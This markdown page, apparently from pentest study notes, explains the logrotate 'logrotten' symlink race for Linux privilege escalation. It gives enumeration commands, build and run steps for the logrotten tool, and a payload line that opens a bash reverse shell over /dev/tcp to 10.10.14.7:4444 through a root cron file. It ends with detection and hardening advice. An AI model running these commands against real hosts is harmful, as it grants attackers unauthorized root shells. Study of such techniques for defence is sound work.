# Logrotate (Logrotten)

**`logrotate` runs as root and, if you can write to a log file it rotates, a race in how it recreates the rotated file (`logrotten`) lets you win a symlink/hardlink swap and have root write your content to an arbitrary path — typically a cron file, `/etc/passwd`, or a `.so`.** The vulnerability is not in logrotate's code so much as in the common configuration where an unprivileged service or user controls a log file that root's logrotate then processes with `create`. It is a reliable escalation on hosts where you already control an application's log directory.

## Prerequisites

- Write access to a log file (or its directory) that **root's** logrotate rotates.
- A logrotate config using `create` (default) rather than `copytruncate`.

```bash
# what does root rotate, and can you write any of it?
cat /etc/logrotate.conf /etc/logrotate.d/* 2>/dev/null
ls -la /var/log/<app>/    # writable by you?
```

## Exploitation with logrotten

`logrotten` watches the log file and, at the moment logrotate rotates it, swaps in a symlink so root writes the next log content to your chosen target:

```bash
# untested
git clone https://github.com/whotwagner/logrotten.git
cd logrotten && gcc logrotten.c -o logrotten
# payload: a root cron job that gives you a shell
echo 'bash -c "bash -i >& /dev/tcp/10.10.14.7/4444 0>&1"' > payload
./logrotten -p ./payload /var/log/<app>/access.log
# then trigger a log write; when logrotate runs (or force it), root writes payload to the target
```

Point the target at `/etc/cron.d/`, `/etc/bash_completion.d/`, or a root-run script for execution.

## Detection and defenses

- **Detection:** symlinks appearing in log directories around rotation time, root writing to non-log paths, unexpected cron files.
- **Defenses:** use `copytruncate` for app logs, keep log directories root-owned and non-writable by services, run apps under dedicated users, and enable `fs.protected_symlinks=1` / `fs.protected_hardlinks=1`.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [Below Symlink CVE 2025 27591](Below-Symlink-CVE-2025-27591.md) — a modern log-handling symlink escalation
- [Cron (File Overwrite)](Cron-Jobs-and-Systemd-Timers/Cron-(File-Overwrite).md) — the cron-target payoff of an arbitrary write
- [Critical Linux System File Permissions](Permissions-in-Linux/Critical-Linux-System-File-Permissions.md) — writable log paths as an escalation source
